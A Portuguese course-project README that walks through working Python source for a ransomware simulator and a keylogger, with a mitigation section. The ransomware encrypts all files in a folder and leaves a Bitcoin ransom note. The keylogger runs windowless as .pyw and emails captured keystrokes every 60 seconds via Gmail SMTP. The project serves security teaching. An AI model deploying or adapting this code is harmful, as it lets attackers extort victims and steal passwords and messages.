# Simula-o-de-Ransomware-e-Keylogger-em-Python

# 1 Introdução

Projeto educacional desenvolvido em Python com o objetivo de estudar e simular o funcionamento de dois tipos de malware: ransomware e keylogger. O projeto apresenta uma análise técnica dos códigos, explorando seus mecanismos de funcionamento, possíveis impactos e estratégias de detecção, prevenção e mitigação.

Malware é um software desenvolvido com intenção maliciosa, como roubar informações, espionar usuários ou comprometer o funcionamento de um sistema ou rede de computadores. Essas ameaças podem afetar a confidencialidade, a integridade e a disponibilidade dos dados. Alguns exemplos de malware são vírus, worms, spywares e trojans. Neste projeto, serão analisados dois tipos específicos de malware: ransomware e keylogger.

- **Ransomware** - malware capaz de criptografar arquivos, impedindo o acesso aos seus conteúdos. Geralmente, é utilizado em ataques nos quais o criminoso exige um pagamento para supostamente fornecer a chave de descriptografia e permitir a recuperação dos dados.

- **Keylogger** - malware capaz de registrar as teclas pressionadas pelo usuário, armazenando as informações capturadas em arquivos. Esses registros podem conter dados sensíveis, como senhas e mensagens, e posteriormente podem ser enviados ao atacante.

**OBSERVAÇÃO:** Os códigos analisados neste projeto possuem finalidade exclusivamente educacional e foram disponibilizados durante o curso Santander - Cibersegurança do Zero à Prática, oferecido pela DIO.me. Os exemplos são utilizados para fins de estudo e análise técnica, devendo ser executados exclusivamente em ambientes controlados e com autorização. Seu uso para atividades maliciosas ou para comprometer sistemas e informações de terceiros não é permitido.

## Sumário
- [Introdução](#1-introdução)
- [Ransomware](#2-ransomware)
- [Keylogger](#3-keylogger)

# 2 Ransomware

## 2.1 Analise do código

### Bibliotecas

``` Python
from cryptography.fernet import Fernet
import os
```

- ``cryptography.fernet``: disponibiliza a classe Fernet, utilizada para realizar criptografia e descriptografia simétricas, garantindo também a integridade e autenticidade dos dados.
- ``os``: módulo que permite interagir com o sistema operacional, incluindo a navegação por diretórios e a manipulação de caminhos de arquivos.

### Geração e armazenamento da chave

``` Python
def gerar_chave():
    chave = Fernet.generate_key() 
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)
```

- A função gera uma chave criptográfica por meio do método ``Fernet.generate_key()``. Essa chave será utilizada tanto na criptografia quanto na descriptografia dos arquivos. Posteriormente, ela é armazenada no arquivo chave.key, aberto em modo de escrita binária (``wb``).

### Carregamento da chave

``` Python
def carregar_chave():
    return open("chave.key", "rb").read()
```

- Função responsável por recuperar a chave criptográfica armazenada anteriormente no arquivo ``chave.key``. A leitura é realizada em modo binário (``rb``), preservando o formato original da chave para utilização nas operações de criptografia e descriptografia.

### Processo de criptografia

``` Python
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)
```

- A função recebe o caminho de um arquivo e a chave criptográfica. Inicialmente, instancia o objeto Fernet e realiza a leitura dos dados originais em formato binário. Em seguida, utiliza o método encrypt() para criptografar o conteúdo. Por fim, o arquivo original é sobrescrito pelos dados criptografados, impedindo o acesso ao conteúdo original sem a chave correspondente.

### Localização dos arquivos

``` Python
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista
```

- A função percorre recursivamente o diretório informado por meio de ``os.walk()``, identificando os arquivos presentes nas pastas e subpastas. Para cada arquivo encontrado, utiliza ``os.path.join()`` para construir seu caminho completo.

- A condição ``if`` aplica filtros para ignorar arquivos com o nome ``ransomware.py`` e arquivos cuja extensão termina em ``.key``. Os demais caminhos são adicionados à lista, que posteriormente é retornada pela função.

### Criação da mensagem de resgate

``` Python
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envia 1 bitcoin para o endereço X e envie o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para você recuperar seus dados!\n")
```

- A função cria um arquivo de texto chamado LEIA ISSO.txt, contendo uma mensagem informando que os arquivos foram criptografados e exigindo um pagamento em Bitcoin para supostamente fornecer a chave de recuperação. Essa mensagem representa uma característica comum dos ataques de ransommware, nos quais os criminosos utilizam ameaças e exigências financeiras para tentar extorquir as vítimas.

### Função principal 

``` Python
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransoware executado! Arquivos criptografos!")
```

- A função executa as seguintes operações:
1. Chama ``gerar_chave()`` para criar e armazenar a chave criptográfica.
2. Chama ``carregar_chave()`` para recuperar a chave armazenada.
3. Chama ``encontrar_arquivos()`` para localizar os arquivos dentro do diretório test_files.
4. Percorre a lista de arquivos e chama ``criptografar_arquivo()`` para realizar a criptografia de cada um.
5. Chama ``criar_mensagem_resgate()`` para gerar o arquivo com a mensagem de resgate.
6. Exibe uma mensagem no console indicando o término da execução.

### Execução direta

``` Python
if __name__=="__main__":
    main()
```

- A condição ``if __name__ == "__main__"`` garante que a função principal seja executada quando o script for iniciado diretamente.

## 2.2 Executando o script

Após a execução do script, a mensagem "Ransomware executado! Arquivos criptografados!" foi exibida no terminal, indicando que o programa chegou ao final de sua execução.

Para o experimento, foram utilizados dois arquivos de teste (``dados_confidenciais.txt`` e ``senhas.txt``), contendo informações fictícias que simulam dados de um possível alvo.

Após a execução, foi possível verificar que o conteúdo original dos arquivos havia sido substituído pelos dados criptografados, tornando suas informações ilegíveis sem a utilização da chave correspondente.

Esse comportamento representa uma das principais características de um ataque de ransomware: impedir que a vítima acesse seus próprios arquivos e, posteriormente, exigir uma quantia em dinheiro como condição para supostamente fornecer os meios necessários para a recuperação dos dados.

## 2.3 Análise do código de descriptografia

### Bibliotecas

``` Python
from cryptography.fernet import Fernet
import os
```

- Serão utilizadas as mesmas bibliotecas do código de criptografia, Fernet para realizar a descriptografia simétrica e OS para interagir com o sistema operacional, utilizada para procurar os arquivos a serem descriptografados.

### Carregar a chave

``` Python
def carregar_chave():
    return open("chave.key", "rb").read()
```

- Função identica ao código anterior, responsável por recuperar a chave criptográfica armazenada no arquivo ``chave.key``. 

### Processo de descriptografia

``` Python
def descriptografar_arquivo(arquivo,chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_descriptografados = f.decrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)
```

- A função recebe o caminho de um arquivo e a chave criptográfica. Inicialmente, instancia o objeto Fernet e realiza a leitura dos dados criptografados em formato binário. Em seguida, utiliza o método ``decrypt()`` para descriptografar o conteúdo, verificando também sua integridade e autenticidade. Por fim, o arquivo original é sobrescrito pelos dados recuperados, permitindo novamente o acesso ao seu conteúdo.

### Localização dos arquivos

``` Python
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista
```

- Função idêntica à utilizada no código anterior, responsável por percorrer o diretório informado e identificar os arquivos que serão submetidos à descriptografia. Assim como na etapa de criptografia, utiliza `os.walk()` para percorrer as pastas e `os.path.join()` para construir os caminhos completos. A condição `if` ignora o script especificado e os arquivos com extensão `.key`, adicionando os demais arquivos à lista.

### Função principal

``` Python
def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
    print("Arquivos restaurados com sucesso")
```

- A função executa as seguintes operações:
1. Chama ``carregar_chave()`` para recuperar a chave armazenada.
2. Chama ``encontrar_arquivos()`` para localizar os arquivos dentro do diretório test_files.
3. Percorre a lista de arquivos e chama ``decriptografar_arquivo()`` para realizar a criptografia de cada um.
4. Exibe uma mensagem no console indicando o término da execução.
 
### Execução direta

``` Python
if __name__=="__main__":
    main()
```

- A condição ``if __name__ == "__main__"`` garante que a função principal seja executada quando o script for iniciado diretamente.

## 2.4 Execução do script de descriptografia

pós a execução do script, a mensagem "Arquivos restaurados com sucesso" foi exibida no terminal, indicando que o programa chegou ao final de sua execução.

Os dois arquivos de teste que haviam sido criptografados (``dados_confidenciais.txt e senhas.txt``) foram descriptografados com sucesso, recuperando seus conteúdos originais.

Com isso, foi possível verificar o funcionamento do processo inverso de criptografia, demonstrando que a utilização da chave correspondente permite recuperar os dados protegidos pelo Fernet.

# 3 Keylogger

## 3.2 Análise do código 

### Tipo do arquivo

Ao invés de utilizar .py, o keylogger utilizou a extensão pyw, utilizada no Windows para executar scripts Python sem abrir uma janela de console. Isso permite que o programa seja executado sem exibir uma interface de terminal, mas não garante que ele continue funcionando caso o processo seja encerrado.

### Bibliotecas

``` Python
from pynput import keyboard 
import smtplib
from email.mime.text import MIMEText
from threading import Timer 
```

- O módulo ``keyboard`` da biblioteca pynput será responsável por monitorar eventos do teclado.
- O ``smtplib`` disponibiliza recursos para comunicação com servidores SMTP, utilizados no envio de e-mails.
- Módulo ``MIMEText`` da biblioteca ``email.mime.text`` será necessário para formatar o conteúdo.
- Módulo ``Timer`` da biblioteca ``threading`` para agendar o envio do email.

### Iniciação do log

``` Python
log = ""
```

- Cria uma variável do tipo string vazia, que será utilizada para armazenar os caracteres registrados durante a execução.

### Configurações do e-mail

``` Python
EMAIL_ORIGEM = "email_de_teste"
EMAIL_DESTINO = "email_de_teste"
SENHA_EMAIL = "senha"
```

- Define o email de destino, o de origem e a senha do email de origem para que a mensagem seja enviada.

### Enviando e-mail

```Python
def enviar_email():
    global log 
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To']= EMAIL_DESTINO 
        
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar", e)
    
        log = ""
        
    Timer(60, enviar_email).start()
```

- ``global log`` permite que a função acesse e altere a variável log definida fora dela, para adicionar as teclas que forem pressionadas.
- ``if log`` verifica se existe algum conteúdo armazenado antes de montar a mensagem, se existe, o processo continua.
- ``MIMEText(log)`` cria uma mensagem de texto com o conteúdo da variável.
- ``msg['SUBJECT']``, ``msg['From']`` e ``msg['To']`` definem o assunto, destinatário e remetente, respectivamente.
- ``try`` tenta fazer o envio da mensagem formatada, caso ocorra algum erro o ``except`` exibe uma mensagem de erro no terminal.
- O log limpa o conteúdo armazenado e ``Timer(60, enviar_email).start()`` agenda uma nova execução da função após 60 segundos.

### Função de captura das teclas pressionadas

``` Python
def on_press(key):
    global log
    try:
        log+= key.char 
    except AttributeError:
        if key == keyboard.Key.space:
            log +=" "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif keyboard.Key.backspace:
            log+="[<]"
        else:
            pass
```

- A função recebe os eventos de pressionamento do teclado e tenta registrar o caractere correspondente. Quando a tecla não representa um caractere comum, verifica algumas teclas especiais, como espaço e Enter, atribuindo representações específicas a elas. 

### Inicia o script

``` Python
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
```

- ``keyboard.Listener(on_press=on_press)`` cria um ouvinte de eventos do teclado e associa a função on_press aos eventos de pressionamento.
- ``listener.join()`` mantém o fluxo principal do programa aguardando o encerramento do ouvinte.

# 4 Medidas de Prevenção e Mitigação

Algumas medidas que podem ser adotadas para prevenir e mitigar ataques de Ransomware e Keylogger incluem:
- Antivírus e firewall atualizados, o antivírus auxilia na identificação e no bloqueio de arquivos e atividades maliciosas, enquanto o firewall monitora e controla as conexões de rede, contribuindo para a proteção do sistema.
- Ferramentas de segurança com verificação de comportamento, algumas soluções de segurança utilizam análise de comportamento, inteligência artificial e machine learning para identificar atividades anormais que possam indicar uma ameaça.
- Conscientizar usuários, links e anexos maliciosos enviados por e-mail são exemplos de meios utilizados para distribuir malwares. Por isso, é importante orientar os usuários a verificar a procedência de mensagens e arquivos antes de acessá-los.
- Sempre utilizar ambientes de testes controlas (máquinas virtuais ou sandbox, por exemplo) ao analisar possíveis malwares, a fim de reduzir o risco de que o código afete a máquina principal. Esses ambientes também devem ser configurados com cuidado, evitando compartilhamentos desnecessários.

# 5 Conclusão 

Com os experimentos realizados, foi possível observar na prática o funcionamento de dois tipos de malware: ransomware e keylogger. Mesmo em simulações simples, foi possível compreender como essas ameaças podem comprometer a confidencialidade e a disponibilidade de informações.

Os testes também demonstraram a importância de adotar medidas de prevenção, como o uso de ferramentas de segurança, a realização de backups e a conscientização dos usuários. Dessa forma, o estudo contribuiu para compreender melhor os riscos associados aos malwares e a importância de práticas de segurança da informação.
